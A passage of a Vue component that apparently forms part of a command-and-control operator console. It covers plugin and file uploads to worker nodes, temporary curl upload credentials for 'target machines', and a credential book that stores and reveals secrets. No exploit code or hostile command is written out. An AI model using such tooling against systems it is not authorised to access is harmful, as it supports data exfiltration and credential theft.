          type: 'warning',
          confirmButtonText: '删除',
          cancelButtonText: '取消'
        })
      } catch (e) {
        return
      }
      try {
        await this.deleteRow(row, bucket, workerId)
      } catch (e) {
        // 请求层已提示：不谎报成功、也不刷新
        return
      }
      this.$message({ message: '已删除', type: 'success' })
      this.loadCurrent()
    },
    async doUploadPlugin(option) {
      const file = option.file
      this.loading = true
      try {
        const res = await uploadPlugin(file, this.workerId)
        option.onSuccess && option.onSuccess(res)
        this.transfers.unshift({
          id: Date.now(),
          type: 'upload',
          kind: '插件包',
          name: file.name,
          sizeText: formatSize(file.size)
        })
        this.$message({ message: res.message || '插件包已上传并登记', type: 'success' })
        this.bucket = 'plugin'
        this.pluginCategory = 'all'
        this.page = 1
        this.loadCurrent()
      } catch (e) {
        option.onError && option.onError(e)
      } finally {
        this.loading = false
      }
    },
    async doUploadFile(option) {
      const file = option.file
      this.loading = true
      try {
        await uploadStoredFile(file, this.workerId)
        option.onSuccess && option.onSuccess({})
        this.transfers.unshift({
          id: Date.now(),
          type: 'upload',
          kind: '文件存储',
          name: file.name,
          sizeText: formatSize(file.size)
        })
        this.$message({ message: '文件已上传到文件管理节点', type: 'success' })
        this.bucket = 'file'
        this.page = 1
        this.loadCurrent()
      } catch (e) {
        option.onError && option.onError(e)
      } finally {
        this.loading = false
      }
    },
    /* ---- 临时上传凭证（面向只有 curl 的目标机） ---- */
    openCurlKeyDialog() {
      this.curlKeyForm = { ttl: 600, name: '' }
      this.curlKeyDialog = true
    },
    async submitCurlKey() {
      this.curlKeySaving = true
      try {
        const data = await createCurlKey(this.workerId, this.curlKeyForm.ttl)
        this.createdCurl = data || {}
        this.curlKeyDialog = false
        this.curlKeyResultDialog = true
        this.$message({ message: '凭证已生成，请立即复制', type: 'success' })
        this.loadCurlKeys()
      } catch (e) {
        /* 错误已由请求层提示 */
      } finally {
        this.curlKeySaving = false
      }
    },
    async copyCurlCommand() {
      const cmd = (this.curlCommands || []).join('\n')
      if (!cmd) return
      await copyText(cmd)
      this.$message({ message: '命令已复制', type: 'success' })
    },
    /** 关闭回显弹窗后清掉凭证本体：它只该存在这一次。 */
    clearCurlResult() {
      this.createdCurl = {}
    },
    async loadCurlKeys() {
      if (!this.workerId) {
        this.curlKeys = []
        this.curlError = ''
        return
      }
      const seq = ++this.curlSeq
      try {
        const list = await listCurlKeys(this.workerId)
        if (seq !== this.curlSeq) return
        this.curlKeys = list
        this.curlError = ''
      } catch (e) {
        if (seq !== this.curlSeq) return
        // 节点未升级时静默失败：提示就地展示，不打断同页其它操作。
        this.curlKeys = []
        this.curlError = (e && e.message) || '查询临时上传凭证失败'
      }
    },
    /**
     * 加载凭据本条目（元数据）。
     *
     * 节点未声明凭据本能力时静默失败，提示就地展示。
     */
    async loadCredentials() {
      // 明文不留存：重新拉列表即清空已取回的明文。
      this.credSecrets = {}
      // 刷新列表后旧勾选可能已不存在，统一清空，避免批量删除作用到不可见条目。
      this.credSelection = []
      if (!this.workerId) {
        this.credentials = []
        this.credError = ''
        return
      }
      const seq = ++this.credSeq
      try {
        const list = await listCredentials(this.workerId)
        if (seq !== this.credSeq) return
        this.credentials = list
        this.credError = ''
      } catch (e) {
        if (seq !== this.credSeq) return
        this.credentials = []
        this.credError = (e && e.message) || '查询凭据本失败'
      }
    },
    /**
     * 按需取回（或再次隐藏）一条凭据的明文。
     *
     * 明文只在这次响应里出现一次：页面不缓存，刷新列表即清空。
     */
    async toggleCredentialSecret(row) {
      if (!row || !row.id) return
      if (this.credSecrets[row.id]) {
        const next = { ...this.credSecrets }
        delete next[row.id]
        this.credSecrets = next
        return
      }
      try {
        const data = await getCredentialSecret(this.workerId, row.id)
        this.credSecrets = { ...this.credSecrets, [row.id]: data.secret || '' }
      } catch (e) {
        /* 请求层已提示，这里不再弹第二次 */
      }
    },
    /** 复制已取回的明文。 */
    copyCredSecret(row) {
      const secret = this.credSecrets[row.id]
      if (!secret) return
      copyText(secret)
      this.$message({ message: '已复制凭据明文', type: 'success' })
    },
    /** 打开录入弹窗；传入条目即为替换（否则新建）。 */
    openCredentialDialog(row) {
      this.credForm = row
        ? { id: row.id, username: row.username || '', kind: row.kind || 'pw', secret: '', remark: row.remark || '' }
        : { id: '', username: '', kind: 'pw', secret: '', remark: '' }
      this.credDialog = true
    },
    /** 打开替换弹窗（保留 id，其余字段留空由操作员重填）。 */
    editCredential(row) {
      this.openCredentialDialog(row)
    },
    async submitCredential() {
      const f = this.credForm
      if (!f.username.trim() || !f.secret) {
        this.$message({ message: '请填写用户名与凭据材料', type: 'warning' })
        return
      }
      this.credSaving = true
      try {
        await saveCredential({
          fileworker: this.workerId,
          id: f.id,
          username: f.username.trim(),
          kind: f.kind,
          secret: f.secret,
          remark: f.remark
        })
        // 明文用完即弃：不在页面任何地方留存。
        this.credForm.secret = ''
        this.credDialog = false
        this.$message({ message: '凭据已保存', type: 'success' })
        await this.loadCredentials()
      } catch (e) {
        this.$message({ message: (e && e.message) || '保存凭据失败', type: 'error' })
      } finally {
        this.credSaving = false
      }
    },
    async removeCredential(row) {
      try {
        await this.$confirm(`确认删除凭据「${row.username || row.id}」？删除后不可恢复。`, '删除确认', {
          type: 'warning',
          confirmButtonText: '删除',
          cancelButtonText: '取消'
        })
      } catch (e) {
        return
      }
      try {
        await deleteCredential(row.id, this.workerId)
        this.$message({ message: '凭据已删除', type: 'success' })
        await this.loadCredentials()
      } catch (e) {
        this.$message({ message: (e && e.message) || '删除凭据失败', type: 'error' })
      }
    },
    /**
     * 批量删除选中的凭据：逐条调用既有删除接口，单项失败不中断其余项。
     *
     * 凭据密文在 cred 桶里，删除后不可恢复；与单条删除一致，需要 host:danger。
     */
    async batchRemoveCredentials() {
      if (this.credBatchDeleting) return
      if (!this.canCredDanger) {
        this.$message({ message: '没有删除凭据的权限', type: 'warning' })
        return
      }
      const rows = this.credSelection.slice()
      if (!rows.length) {
        this.$message({ message: '没有可删除的选中凭据', type: 'warning' })
        return
      }
      const workerId = this.workerId
      try {
        await this.$confirm(
          `确认删除选中的 ${rows.length} 条凭据？删除后不可恢复，对应密文将一并删除。`,
          '批量删除确认',
          {
            type: 'warning',
            confirmButtonText: '确认删除',
            cancelButtonText: '取消'
          }
        )
      } catch (e) {
        return
      }
      this.credBatchDeleting = true
      try {
        const outcome = await settleBatch(rows, (row) => deleteCredential(row.id, workerId))
        this.$message({
          message: batchOutcomeText(outcome, { verb: '删除', unit: '条' }),
          type: outcome.failed ? 'warning' : 'success'
        })
      } finally {
        this.credBatchDeleting = false
      }
      await this.loadCredentials()
    },
    /** 凭据类型的展示口径（未知类型按原样显示）。 */
    credKindMeta(kind) {
      return CRED_KIND_META[kind] || { label: kind || '-', color: 'info' }
    },
    /** 最近使用时间（0 表示从未使用）。 */
    credTimeText(ts) {
      if (!ts) return '从未使用'
      return new Date(Number(ts) * 1000).toLocaleString()
    },
    async revokeCurl(row) {
      try {
        await this.$confirm('撤销后该凭证立即不可用，确认撤销？', '撤销确认', {
          type: 'warning',
          confirmButtonText: '撤销',
          cancelButtonText: '取消'
        })
      } catch (e) {
        return
      }
      try {
        await revokeCurlKey(row.key_id, this.workerId)
        this.$message({ message: '已撤销', type: 'success' })
      } catch (e) {
        /* 错误已由请求层提示 */
      }
      this.loadCurlKeys()
    },
    /** 凭证剩余有效期文案。 */
    curlExpireText(expires) {
      const ts = Number(expires) || 0
      if (!ts) return '-'
      const left = ts - Math.floor(Date.now() / 1000)
      if (left <= 0) return '已过期'
      if (left < 60) return left + ' 秒后过期'
      return Math.ceil(left / 60) + ' 分钟后过期'
    },
    /** 凭证状态的展示标签。 */
    curlStateMeta(state) {
      if (state === 'active') return { label: '可用', color: 'success' }
      if (state === 'expired') return { label: '已过期', color: 'info' }
      if (state === 'revoked') return { label: '已撤销', color: 'danger' }
      return { label: state || '-', color: 'info' }
    },
    formatSize
  }
}
</script>

<style scoped>
.bar-row {
  display: flex;
  align-items: center;
  flex-wrap: wrap;
  gap: 9px;
}
/* 分区分页：卡片底部固定一行，表格吸收剩余高度 */
.pager {
  display: flex;
  justify-content: flex-end;
  padding: 10px 16px;
  border-top: 1px solid var(--c2-border);
}
.plugin-name {
  display: flex;
  flex-direction: column;
  min-width: 0;
  line-height: 1.35;
}
.plugin-name > span {
  overflow: hidden;
  text-overflow: ellipsis;
  white-space: nowrap;
}
.cred-secret {
  display: flex;
  flex-direction: column;
  gap: 4px;
  min-width: 0;
}
.cred-secret-ops {
  display: flex;
  gap: 10px;
}
.secret-text {
  font-size: 11.5px;
  line-height: 1.5;
  color: var(--c2-text-2);
  white-space: pre-wrap;
  word-break: break-all;
  max-height: 88px;
  overflow: auto;
}
.empty-tip {
  display: flex;
  align-items: center;
  justify-content: center;
  gap: 9px;
  padding: 32px 0;
  color: var(--c2-text-3);
  font-size: 12.5px;
}
.empty-tip i {
  font-size: 22px;
  opacity: 0.6;
}
.side-panel {
  margin-bottom: 14px;
}
.store-row {
  display: flex;
  align-items: center;
  justify-content: space-between;
  font-size: 12.5px;
  margin-bottom: 5px;
}
.bucket-row {
  display: flex;
  align-items: center;
  justify-content: space-between;
  font-size: 12px;
  padding: 4px 0;
  border-bottom: 1px dashed var(--c2-border);
}
.bucket-row:last-child {
  border-bottom: none;
}
.s-label {
  color: var(--c2-text-3);
}
.s-val {
  color: var(--c2-text);
}
.task {
  display: flex;
  align-items: center;
  gap: 10px;
  padding: 8px 0;
  border-bottom: 1px dashed var(--c2-border);
}
.task:last-child {
  border-bottom: none;
}
.t-name {
  font-size: 12px;
  color: var(--c2-text-2);
}
.t-sub {
  font-size: 10.5px;
  color: var(--c2-text-3);
  margin-top: 2px;
}
/* 页签与工具条 */
.file-tabs {
  flex: 1 1 auto;
  min-height: 0;
}
.file-tabs :deep(.el-tabs__header) {
  margin-bottom: 14px;
}
/* 页签内容铺满：文件对象列表与侧栏一起吸收剩余高度 */
.file-tabs :deep(.file-pane) {
  display: flex;
  flex-direction: column;
  gap: 14px;
  height: 100%;
}
.file-tabs :deep(.objects-pane > .panel:first-child) {
  flex: none;
}
.file-tabs :deep(.solo-pane > .panel) {
  flex: 1 1 auto;
  min-height: 0;
}
.file-tabs :deep(.solo-pane > .panel > .panel-body) {
  flex: 1 1 auto;
  min-height: 0;
  overflow: auto;
}
.file-grid {
  flex: 1 1 auto;
  min-height: 0;
  align-items: stretch;
  grid-template-rows: minmax(0, 1fr);
}
.file-main {
  min-height: 0;
  display: flex;
  flex-direction: column;
}
.file-side {
  display: flex;
  flex-direction: column;
  gap: 14px;
  min-height: 0;
  overflow-y: auto;
  /* 侧栏内容通常高于一屏：保留滚动条槽位，避免出现滚动条时卡片横向跳动 */
  scrollbar-gutter: stable;
  scrollbar-width: thin;
  scrollbar-color: var(--c2-border-strong) transparent;
  padding-right: 2px;
}
.file-side::-webkit-scrollbar {
  width: 8px;
}
.file-side::-webkit-scrollbar-thumb {
  background: var(--c2-border-strong);
  border-radius: 4px;
}
.file-side .side-panel {
  flex: none;
  margin-bottom: 0;
}
/* 「本次操作」吸收侧栏剩余高度 */
.file-side .side-panel:last-child {
  flex: 1 1 auto;
  min-height: 140px;
  display: flex;
  flex-direction: column;
}
.file-side .side-panel:last-child > .panel-body {
  flex: 1 1 auto;
  min-height: 0;
  overflow: auto;
}
/* 工具条里的文件管理节点：三个页签共用同一份选择状态 */
.ctx-field {
  display: flex;
  align-items: center;
  gap: 8px;
}
.ctx-label {
  font-size: 12px;
  color: var(--c2-text-3);
  white-space: nowrap;
}
/* 临时上传凭证面板 */
.hint {
  font-size: 12px;
  color: var(--c2-text-3);
  line-height: 1.6;
  margin-bottom: 9px;
}
.curl-error {
  margin-top: 8px;
  font-size: 11.5px;
  line-height: 1.5;
  color: #e6a23c;
}
.warn-box {
  padding: 10px 12px;
  margin-bottom: 12px;
  border: 1px solid rgba(230, 162, 60, 0.4);
  background: rgba(230, 162, 60, 0.1);
  border-radius: var(--c2-radius);
  color: #e6a23c;
  font-size: 13px;
}
.key-show {
  padding: 14px;
  border: 1px dashed var(--c2-border-strong);
  border-radius: var(--c2-radius);
  font-size: 18px;
  letter-spacing: 1px;
  text-align: center;
  user-select: all;
  background: var(--c2-panel-2, rgba(255, 255, 255, 0.03));
}
pre.code {
  margin: 0 0 8px;
  padding: 10px 12px;
  border: 1px solid var(--c2-border);
  border-radius: var(--c2-radius);
  background: var(--c2-panel-2, rgba(255, 255, 255, 0.03));
  color: var(--c2-text-2);
  font-family: var(--c2-mono, monospace);
  font-size: 11.5px;
  line-height: 1.6;
  white-space: pre-wrap;
  word-break: break-all;
}

@media (max-width: 720px) {
  .bar-row {
    gap: 8px;
  }
  .bar-row > .el-radio-group {
    margin-left: 0 !important;
    width: 100%;
  }
  .bar-row > .flex-1 {
    display: none;
  }
  .bar-row > .el-input {
    flex: 1 1 100%;
    width: 100% !important;
  }
  .bar-row > .el-button,
  .bar-row > .el-upload {
    flex: 1 1 auto;
  }
  .bar-row > .el-upload .el-button {
    width: 100%;
  }
  /* 工具条里的节点选择占满整行 */
  .ctx-field {
    width: 100%;
  }
  .ctx-field .node-select {
    width: 100% !important;
  }
}
</style>
